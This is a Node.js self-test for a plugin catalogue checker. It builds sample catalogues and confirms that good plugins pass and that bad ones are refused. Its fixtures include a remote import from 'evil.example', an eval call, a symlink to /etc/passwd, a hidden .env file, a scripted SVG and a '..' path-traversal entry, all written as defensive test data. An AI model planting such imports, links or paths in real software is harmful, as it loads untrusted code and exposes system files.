#!/usr/bin/env node
// Self-test of the catalogue checker: node sviluppo/strumenti/catalogo/prova.js
// Builds small catalogues in a temp folder (from the examples/plugins templates) and checks that good
// plugins pass and each kind of bad plugin is refused for the right reason.
'use strict';
const fs = require('fs'), path = require('path'), os = require('os');
const { spawnSync } = require('child_process');
const TOOL = path.resolve(__dirname, 'catalogo.js'), REPO = path.resolve(__dirname, '..', '..', '..');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'catalogo-prova-'));
let failed = 0;
const run = (root, ...a) => spawnSync('node', [TOOL, ...a, '--root', root], { encoding: 'utf8' });
const ok = (name, cond, extra) => { console.log(`${cond ? '✓' : '✗'} ${name}`); if (!cond) { failed++; if (extra) console.log(extra); } };

function catalog(name, build) {
  const root = path.join(tmp, name);
  fs.mkdirSync(path.join(root, 'catalogo-plugins', 'plugins'), { recursive: true });
  fs.writeFileSync(path.join(root, 'catalogo-plugins', 'lista-nera.json'), '{"format":1,"blocked":[]}');
  build(root);
  return root;
}
function add(root, id, from, patch = {}, extra = {}) {
  const dst = path.join(root, 'catalogo-plugins', 'plugins', id);
  fs.cpSync(path.join(REPO, 'examples', 'plugins', from), dst, { recursive: true });
  const f = path.join(dst, 'plugin.json');
  const m = { ...JSON.parse(fs.readFileSync(f, 'utf8')), id, author: 'Someone', source: 'https://github.com/someone/' + id, pegi: 3, ...patch };
  for (const k of Object.keys(m)) if (m[k] === null) delete m[k];
  fs.writeFileSync(f, JSON.stringify(m, null, 2));
  fs.writeFileSync(path.join(dst, 'README.md'), '# ' + id + '\nWhat it does.\n');
  fs.writeFileSync(path.join(dst, 'CONTRIBUTING.md'), '# Contributing\nReport bugs in the forum.\n');
  fs.writeFileSync(path.join(dst, 'LICENSE'), 'MIT License\n');
  for (const [rel, content] of Object.entries(extra)) { fs.mkdirSync(path.dirname(path.join(dst, rel)), { recursive: true }); fs.writeFileSync(path.join(dst, rel), content); }
  return dst;
}
const reindex = root => run(root, 'indice');
const FULL = { access: 'full', fullAccessReason: 'It must wrap dice.roll, which the sandbox cannot reach.' };

// good ones
let r = catalog('buono', root => { add(root, 'tema-uno', 'parchment-theme'); add(root, 'critici', 'critical-hits'); add(root, 'completo', 'full-access-example', FULL); reindex(root); });
let o = run(r, 'check');
ok('good catalogue passes', o.status === 0, o.stdout);
ok('full access is flagged for the reviewer', /FULL ACCESS/.test(o.stdout));

// every bad case: [name, builder, text expected in the output]
const bad = [
  ['missing index entry', root => { add(root, 'x-plugin', 'parchment-theme'); }, /not in indice\.json/],
  ['wrong licence', root => { add(root, 'x-plugin', 'parchment-theme', { license: 'Proprietary' }); reindex(root); }, /«license»/],
  ['no source', root => { add(root, 'x-plugin', 'parchment-theme', { source: null }); reindex(root); }, /«source»/],
  ['folder ≠ id', root => { const d = add(root, 'x-plugin', 'parchment-theme'); fs.renameSync(d, d.replace('x-plugin', 'other')); }, /must be the same/],
  ['undeclared permission', root => { add(root, 'x-plugin', 'critical-hits', { permissions: ['chat.read'] }); reindex(root); }, /does not declare/],
  ['full access without reason', root => { add(root, 'x-plugin', 'full-access-example', { fullAccessReason: null }); reindex(root); }, /fullAccessReason/],
  ['eval', root => { add(root, 'x-plugin', 'full-access-example', FULL, { 'client.js': 'export function activate(){ eval("1") }' }); reindex(root); }, /eval/],
  ['remote import', root => { add(root, 'x-plugin', 'full-access-example', FULL, { 'client.js': 'import "https://evil.example/a.js";' }); reindex(root); }, /internet/],
  ['executable', root => { add(root, 'x-plugin', 'parchment-theme', {}, { 'tool.js': '#!/bin/sh\n' }); reindex(root); }, /program or an archive/],
  ['forbidden type', root => { add(root, 'x-plugin', 'parchment-theme', {}, { 'a.exe': 'hi' }); reindex(root); }, /not allowed in the catalogue/],
  ['hidden file', root => { add(root, 'x-plugin', 'parchment-theme', {}, { '.env': 'x' }); reindex(root); }, /hidden file/],
  ['too big', root => { add(root, 'x-plugin', 'parchment-theme', {}, { 'a.png': Buffer.alloc(1.5 * 1024 * 1024, 1), 'b.png': Buffer.alloc(900 * 1024, 1) }); reindex(root); }, /maximum/],
  ['svg with script', root => { add(root, 'x-plugin', 'parchment-theme', {}, { 'a.svg': '<svg><script>1</script></svg>' }); reindex(root); }, /SVG/],
  ['symlink', root => { const d = add(root, 'x-plugin', 'parchment-theme'); fs.symlinkSync('/etc/passwd', path.join(d, 'p.txt')); reindex(root); }, /is a link/],
  ['stale hash', root => { add(root, 'x-plugin', 'parchment-theme'); reindex(root); fs.appendFileSync(path.join(root, 'catalogo-plugins/plugins/x-plugin/style.css'), '\n/* x */'); }, /does not match/],
  ['blocklisted', root => { add(root, 'x-plugin', 'parchment-theme'); reindex(root); fs.writeFileSync(path.join(root, 'catalogo-plugins/lista-nera.json'), '{"format":1,"blocked":[{"id":"x-plugin","reason":"bad"}]}'); }, /blocklist/]
];
for (const [name, build, re] of bad) {
  const root = catalog('cattivo-' + name.replace(/\W+/g, '-'), build);
  const out = run(root, 'check');
  ok(`refused: ${name}`, out.status === 1 && re.test(out.stdout), out.stdout);
}

// updates need a new version; new permissions are shown
const base = catalog('base', root => { add(root, 'critici', 'critical-hits'); reindex(root); });
const same = catalog('upd-same', root => { const d = add(root, 'critici', 'critical-hits', {}, { 'client.js': fs.readFileSync(path.join(REPO, 'examples/plugins/critical-hits/client.js'), 'utf8') + '\n// changed' }); reindex(root); });
o = spawnSync('node', [TOOL, 'check', '--root', same, '--base', base], { encoding: 'utf8' });
ok('changed files with the same version are refused', o.status === 1 && /raise «version»/.test(o.stdout), o.stdout);
const up = catalog('upd-ok', root => { add(root, 'critici', 'critical-hits', { version: '1.1.0', permissions: ['chat.read', 'chat.write', 'chat.commands', 'ui.buttons', 'ui.notify'] }, { 'client.js': fs.readFileSync(path.join(REPO, 'examples/plugins/critical-hits/client.js'), 'utf8') + '\n// changed' }); reindex(root); });
o = spawnSync('node', [TOOL, 'check', '--root', up, '--base', base], { encoding: 'utf8' });
ok('a new version passes and is flagged as an update', o.status === 0 && /UPDATE of an accepted plugin/.test(o.stdout), o.stdout);

// includi: copies only what passes
const dest = path.join(tmp, 'inclusi');
o = spawnSync('node', [TOOL, 'includi', '--root', r, '--dest', dest], { encoding: 'utf8' });
ok('includi copies the accepted plugins', o.status === 0 && fs.existsSync(path.join(dest, 'critici', 'plugin.json')) && fs.existsSync(path.join(dest, 'completo', 'client.js')), o.stdout + o.stderr);
const badCat = path.join(tmp, 'cattivo-stale-hash');
o = spawnSync('node', [TOOL, 'includi', '--root', badCat, '--dest', path.join(tmp, 'inclusi2')], { encoding: 'utf8' });
ok('includi refuses a catalogue that does not pass', o.status === 1 && !fs.existsSync(path.join(tmp, 'inclusi2', 'x-plugin')), o.stdout + o.stderr);

// paths
const pf = path.join(tmp, 'paths.txt');
const paths = (txt) => { fs.writeFileSync(pf, txt); return spawnSync('node', [TOOL, 'paths', pf], { encoding: 'utf8' }); };
ok('paths: one plugin + index is fine', paths('catalogo-plugins/plugins/a/plugin.json\ncatalogo-plugins/indice.json\n').status === 0);
ok('paths: touching the server is refused', paths('catalogo-plugins/plugins/a/plugin.json\nserver/plugins.js\n').status === 1);
ok('paths: touching the blocklist is refused', paths('catalogo-plugins/lista-nera.json\n').status === 1);
ok('paths: two plugins are refused', paths('catalogo-plugins/plugins/a/x.css\ncatalogo-plugins/plugins/b/x.css\n').status === 1);
ok('paths: .. is refused', paths('catalogo-plugins/plugins/a/../../../x\n').status === 1);

// author = GitHub username of whoever sends the plugin
for (const [nome, autore] of [['Mario Rossi', 'a real name'], ['mario@example.com', 'an email'], ['LIBRE VTT', 'a team name'], ['-mario', 'a bad username']]) {
  const rr = catalog('autore-' + autore.replace(/\W+/g, ''), root => { add(root, 'tema-x', 'parchment-theme', { author: nome }); });
  ok('author «' + nome + '» (' + autore + ') is refused', run(rr, 'indice').status === 1 || run(rr, 'check').status === 1);
}
{
  const rr = catalog('autore-pr', root => { add(root, 'tema-x', 'parchment-theme', { author: 'mario-rossi' }); reindex(root); });
  ok('author = PR sender passes', spawnSync('node', [TOOL, 'check', '--root', rr, '--base', rr, '--author', 'Mario-Rossi'], { encoding: 'utf8' }).status === 0);
  const base = catalog('autore-base', root => {});
  ok('author ≠ PR sender fails', spawnSync('node', [TOOL, 'check', '--root', rr, '--base', base, '--author', 'qualcun-altro'], { encoding: 'utf8' }).status === 1);
}

// dco
const g = path.join(tmp, 'git'); fs.mkdirSync(g);
const git = (...a) => spawnSync('git', ['-c', 'user.name=T', '-c', 'user.email=t@example.com', ...a], { cwd: g, encoding: 'utf8' });
git('init', '-q'); fs.writeFileSync(path.join(g, 'a'), '1'); git('add', '.'); git('commit', '-q', '-m', 'base');
const baseSha = git('rev-parse', 'HEAD').stdout.trim();
fs.writeFileSync(path.join(g, 'a'), '2'); git('commit', '-qa', '-s', '-m', 'signed');
let head = git('rev-parse', 'HEAD').stdout.trim();
ok('dco: signed commit passes', spawnSync('node', [TOOL, 'dco', baseSha, head, '--root', g], { encoding: 'utf8' }).status === 0);
fs.writeFileSync(path.join(g, 'a'), '3'); git('commit', '-qa', '-m', 'not signed');
head = git('rev-parse', 'HEAD').stdout.trim();
ok('dco: unsigned commit fails', spawnSync('node', [TOOL, 'dco', baseSha, head, '--root', g], { encoding: 'utf8' }).status === 1);

fs.writeFileSync(path.join(g, 'a'), '4'); spawnSync('git', ['-c', 'user.name=mario-rossi', '-c', 'user.email=m@example.com', 'commit', '-qa', '-s', '-m', 'mine'], { cwd: g });
const h2 = git('rev-parse', 'HEAD').stdout.trim(), h1 = git('rev-parse', 'HEAD~1').stdout.trim();
ok('dco: signed with the GitHub username passes', spawnSync('node', [TOOL, 'dco', h1, h2, '--root', g, '--author', 'Mario-Rossi'], { encoding: 'utf8' }).status === 0);
ok('dco: signed with another name fails', spawnSync('node', [TOOL, 'dco', h1, h2, '--root', g, '--author', 'someone-else'], { encoding: 'utf8' }).status === 1);

fs.rmSync(tmp, { recursive: true, force: true });
console.log(failed ? `\n${failed} FAILED` : '\nall good');
process.exit(failed ? 1 : 0);
